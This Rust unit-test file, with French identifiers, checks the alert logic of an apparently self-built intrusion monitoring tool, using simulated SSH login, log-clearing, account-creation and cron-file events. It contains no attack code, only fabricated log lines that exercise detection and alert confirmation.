fn agent_dit(ts: i64, quoi: &'static str) -> EvenementBrut<'static> {
    EvenementBrut::nouveau(Source::Agent, ts).origine(quoi)
}

#[test]
fn un_signal_ecarte_n_impose_pas_le_silence() {
    let mut b = Banc::nouveau();
    let t = a(9, 9, 0, 0);
    // Relancée aussitôt, deux fois de suite : écarté, sur une seule ligne.
    for i in 0..2 {
        b.jouer(2, agent_dit(t + i * 10 * MINUTE, "arret_service"));
        b.jouer(2, agent_dit(t + i * 10 * MINUTE + 20_000, "demarrage"));
    }
    b.tic(t + 30 * MINUTE);
    assert!(b.a_traiter().is_empty());
    assert_eq!(b.ecartes().len(), 1);
    // Une heure plus tard, arrêtée pour de bon : le matin ne doit pas le cacher.
    b.jouer(2, agent_dit(t + HEURE, "arret_service"));
    b.tic(t + HEURE + 6 * MINUTE);
    assert_eq!(b.a_traiter().iter().map(|x| x.2.as_str()).collect::<Vec<_>>(), ["NX-PRO-08"]);
}

#[test]
fn une_reponse_ne_vaut_que_pour_ce_qui_a_ete_confirme() {
    let mut b = Banc::nouveau();
    let t = a(9, 10, 0, 0);
    let entree = |ts, ip: &str| linux(ts, "sshd-session", &format!("Accepted password for paul from {ip} port 50000 ssh2"));
    b.jouer(2, entree(t, "203.0.113.9"));
    assert_eq!(b.a_traiter().len(), 1);
    let p = regles::charger(None);
    let id = b.a_traiter()[0].0;
    let r = crate::web::alertes::enregistrer_reponse(&mut b.m.base, &p, id, true, None, "Léa", t + 5 * MINUTE);
    assert!(matches!(r, Ok(true)));
    b.m.recharger(t + 5 * MINUTE).unwrap();
    // La même adresse : confirmée, silence.
    b.jouer(2, entree(t + 20 * MINUTE, "203.0.113.9"));
    assert_eq!(b.a_traiter().len(), 1);
    // Une autre adresse sur le même compte : personne ne l'a confirmée.
    b.jouer(2, entree(t + 40 * MINUTE, "198.51.100.77"));
    assert_eq!(b.a_traiter().len(), 2, "{:?}", b.alertes());
}

#[test]
fn une_alerte_resolue_qui_recommence_revient() {
    let mut b = Banc::nouveau();
    let t = a(9, 10, 0, 0);
    let arret = |ts| win(ts, "Security", 1102, &[("SubjectUserName", "x")]);
    b.jouer(1, arret(t));
    assert_eq!(b.a_traiter().len(), 1);
    b.m.base.execute("UPDATE alertes SET statut='resolue', close=?1", [t + 10 * MINUTE]).unwrap();
    b.m.recharger(t + 10 * MINUTE).unwrap();
    b.jouer(1, arret(t + 15 * MINUTE));
    assert_eq!(b.a_traiter().len(), 1, "la queue de l'incident");
    b.jouer(1, arret(t + 90 * MINUTE));
    assert_eq!(b.a_traiter().len(), 2, "cela recommence");
}

#[test]
fn une_installation_n_excuse_pas_le_pirate() {
    // Le pirate lance « apt install » pour se fondre dans une mise à jour.
    let mut b = Banc::nouveau();
    let t = a(9, 10, 0, 0);
    b.jouer(2, linux(t, "systemd", "Starting apt-daily-upgrade.service - Daily apt upgrade and clean activities..."));
    // Un logiciel sérieux : compte système avec un accès, fichier livré par le paquet.
    b.jouer(2, linux(t + 1000, "useradd", "new user: name=postgres, UID=115, GID=121, home=/var/lib/postgresql, shell=/bin/bash, from=none"));
    let fichier = |ts, f: &str| EvenementBrut::nouveau(Source::Integrite, ts).champ("type", "fichier").champ("fichier", f.to_string()).champ("categorie", "tâches automatiques").champ("changement", "cree");
    b.jouer(2, fichier(t + 2000, "/etc/cron.d/postgresql").champ("maj", "oui"));
    b.tic(t + 5 * MINUTE);
    assert!(b.a_traiter().is_empty(), "{:?}", b.alertes());
    // Ce qui ne vient d'aucun paquet garde tout son poids.
    b.jouer(2, linux(t + 6 * MINUTE, "useradd", "new user: name=support2, UID=1001, GID=1001, home=/home/support2, shell=/bin/bash, from=/dev/pts/0"));
    assert_eq!(b.a_traiter().len(), 1, "{:?}", b.alertes());
    b.jouer(2, fichier(t + 7 * MINUTE, "/etc/cron.d/maj"));
    let n: i64 = b.m.base.query_row("SELECT COUNT(*) FROM signaux WHERE alerte=?1", [b.a_traiter()[0].0], |l| l.get(0)).unwrap();
    assert_eq!(n, 2, "le fichier du pirate rejoint l'alerte");
}

#[test]
fn un_oui_ne_couvre_que_ce_qui_etait_affiche() {
    use crate::web::alertes::{dossier, enregistrer_reponse};
    let mut b = Banc::nouveau();
    let p = regles::charger(None);
    let t = a(9, 10, 0, 0);
    let compte = |ts, n: &str| linux(ts, "useradd", &format!("new user: name={n}, UID=1010, GID=1010, home=/home/{n}, shell=/bin/bash, from=/dev/pts/0"));
    b.jouer(2, compte(t, "stagiaire"));
    let id = b.a_traiter()[0].0;
    let avant = dossier(&b.m.base, &p, id).ok().unwrap();
    assert!(avant.aussi.is_empty());
    // Pendant que le gérant lit la question, un second compte apparaît.
    b.jouer(2, compte(t + 5 * MINUTE, "support2"));
    assert_eq!(b.a_traiter().len(), 1, "une seule question, qui dit tout");
    let r = enregistrer_reponse(&mut b.m.base, &p, id, true, Some(avant.vus), "Léa", t + 6 * MINUTE);
    assert!(matches!(&r, Err(e) if e.0 == axum::http::StatusCode::CONFLICT), "le second compte n'a pas été montré");
    let apres = dossier(&b.m.base, &p, id).ok().unwrap();
    assert_eq!(apres.signaux.len(), 2);
    assert!(apres.aussi.len() == 1 && apres.aussi[0].contains("« support2 »"), "{:?}", apres.aussi);
    assert!(apres.vus > avant.vus);
    let r = enregistrer_reponse(&mut b.m.base, &p, id, true, Some(apres.vus), "Léa", t + 7 * MINUTE);
    assert!(matches!(r, Ok(true)));
}

#[test]
fn l_installation_n_excuse_que_nos_propres_comptes() {
    let mut b = Banc::nouveau();
    let t = a(9, 10, 0, 0);
    let etat = EtatAgent { nom: "SRV-FICHIERS".into(), version: "9.9.9".into(), ..Default::default() };
    b.m.traiter(2, "192.168.1.50", Lot { v: 1, envoye: t, etat: Some(etat), ev: vec![] }, t).unwrap();
    let compte = |ts, n: &str| linux(ts, "useradd", &format!("new user: name={n}, UID=1010, GID=1010, home=/home/{n}, shell=/bin/bash, from=/dev/pts/0"));
    b.jouer(2, compte(t + 1000, "nexlog-agent"));
    assert!(b.a_traiter().is_empty(), "{:?}", b.alertes());
    b.jouer(2, compte(t + 2000, "support-nexlog"));
    assert_eq!(b.a_traiter().len(), 1);
}
